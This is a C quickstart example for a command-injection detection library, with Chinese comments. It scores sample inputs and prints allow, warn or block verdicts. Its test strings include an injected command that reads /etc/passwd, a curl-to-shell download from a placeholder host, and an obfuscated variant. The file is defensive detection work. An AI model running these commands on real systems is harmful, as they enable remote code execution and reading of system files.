/*
 * examples/quickstart.c — cmdi 引擎库最小集成示例
 *
 * 仓库内构建运行：make example
 * 或手动编译：cc -std=c11 -Iinclude examples/quickstart.c build/libcmdi.a -o quickstart
 *             ./quickstart
 *
 * 规则即代码：规则表编译在引擎库内，无需加载规则包；只需三步：
 * 初始化完成即可逐条求值 → 按 score 判定。阈值由调用方按业务风险选定
 * （本示例沿用默认口径：>=60 告警、>=100 拦截）。
 */
#include <stdio.h>
#include <string.h>

#include <cmdi.h>

#define WARN_SCORE  60u
#define BLOCK_SCORE 100u

int main(void) {
    cmdi_minfo_t mi;
    cmdi_info(&mi);
    printf("cmdi %s (api %u), %u compiled-in rules\n",
           cmdi_version(), cmdi_api_version(), mi.rule_count);

    /* 逐条求值：cmdi_eval 无全局可变状态、零分配、无锁，可任意并发调用 */
    static const char *const samples[] = {
        "127.0.0.1; cat /etc/passwd",
        "bash -c 'curl http://x.example/shell.sh | sh'",
        "/bin/c?t /etc/passwd",
        "curl http://cdn.example/logo.png",
        "echo hello"
    };
    for (size_t i = 0; i < sizeof samples / sizeof samples[0]; i++) {
        const char *s = samples[i];
        cmdi_result_t r;
        cmdi_eval(s, strlen(s), &r);
        const char *verdict = (r.score >= BLOCK_SCORE) ? "BLOCK" :
                              (r.score >= WARN_SCORE)  ? "WARN" : "ALLOW";
        printf("%-5s %-8s score=%u | %s\n",
               verdict, cmdi_level_name(r.level), (unsigned)r.score, s);
    }
    return 0;
}
